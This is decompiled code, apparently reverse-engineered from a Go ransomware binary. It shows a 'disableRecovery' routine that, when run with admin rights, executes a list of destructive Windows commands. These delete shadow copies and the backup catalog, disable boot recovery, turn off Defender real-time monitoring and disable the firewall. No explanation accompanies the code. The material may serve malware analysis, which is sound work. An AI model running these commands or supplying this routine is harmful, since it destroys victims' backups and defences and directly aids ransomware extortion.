
/* WARNING: Unknown calling convention */
/* Name: main.disableRecovery
   Start: 004dc500
   End: 004dc720 */

void main_disableRecovery(void)

{
  char extraout_AL;
  undefined8 *extraout_RAX;
  exec_Cmd *extraout_RAX_00;
  int extraout_RCX;
  int extraout_RBX;
  int unaff_R14;
  undefined1 in_XMM15 [16];
  int local_a8;
  char **local_a0;
  char *local_98;
  undefined8 local_90;
  char *local_88;
  undefined8 local_80;
  char *local_78;
  undefined8 local_70;
  char *local_68;
  undefined8 local_60;
  char *local_58;
  undefined8 local_50;
  char *local_48;
  undefined8 local_40;
  char *local_38;
  undefined8 local_30;
  runtime__type *local_28;
  undefined **local_20;
  runtime__type *local_18;
  undefined **local_10;
  
                    /* /root/victims/ransom/daf/enc.go:706 */
  while (&local_50 <= *(undefined8 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:706 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:707 */
  main_isAdmin();
  if (extraout_AL != '\0') {
                    /* /root/victims/ransom/daf/enc.go:712 */
    local_28 = &datatype_String_string;
    local_20 = &goss_____Disabling_system_recovery____55fa68;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
    fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_28,1,1);
                    /* /root/victims/ransom/daf/enc.go:714 */
    runtime_duffzero_0x10_0x80((uint4 *)&local_a8,(uint16)in_XMM15);
                    /* /root/victims/ransom/daf/enc.go:715 */
    local_90 = 0x23;
    local_98 = "vssadmin delete shadows /all /quiet";
                    /* /root/victims/ransom/daf/enc.go:716 */
    local_80 = 0x1d;
    local_88 = "wbadmin delete catalog -quiet";
                    /* /root/victims/ransom/daf/enc.go:717 */
    local_70 = 0x29;
    local_78 = "bcdedit /set {default} recoveryenabled no";
                    /* /root/victims/ransom/daf/enc.go:718 */
    local_60 = 0x39;
    local_68 = "bcdedit /set {default} bootstatuspolicy ignoreallfailures";
                    /* /root/victims/ransom/daf/enc.go:719 */
    local_50 = 0x16;
    local_58 = "wmic shadowcopy delete";
                    /* /root/victims/ransom/daf/enc.go:720 */
    local_40 = 0x82;
    local_48 = 
    "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f"
    ;
                    /* /root/victims/ransom/daf/enc.go:721 */
    local_30 = 0x2b;
    local_38 = "netsh advfirewall set allprofiles state off";
                    /* /root/victims/ransom/daf/enc.go:724 */
    local_a0 = &local_98;
    for (local_a8 = 0; local_a8 < 7; local_a8 = local_a8 + 1) {
                    /* /root/victims/ransom/daf/enc.go:725 */
      strings_Fields(*local_a0,local_a0[1]);
                    /* /root/victims/ransom/daf/enc.go:726 */
      if (extraout_RBX != 0) {
                    /* /root/victims/ransom/daf/enc.go:727 */
        os_exec_Command(*extraout_RAX,extraout_RAX[1],
                        (int)extraout_RAX + (uint)((dword)(-(extraout_RCX + -1) >> 0x3f) & 0x10),
                        extraout_RBX + -1,extraout_RCX + -1);
        os_exec___Cmd__Run(extraout_RAX_00);
      }
                    /* /root/victims/ransom/daf/enc.go:724 */
      local_a0 = local_a0 + 2;
    }
                    /* /root/victims/ransom/daf/enc.go:730 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:708 */
  local_18 = &datatype_String_string;
  local_10 = &goss_____Not_running_as_admin__skipping_recovery_disable_55fa58;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
  fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_18,1,1);
                    /* /root/victims/ransom/daf/enc.go:709 */
  return;
}

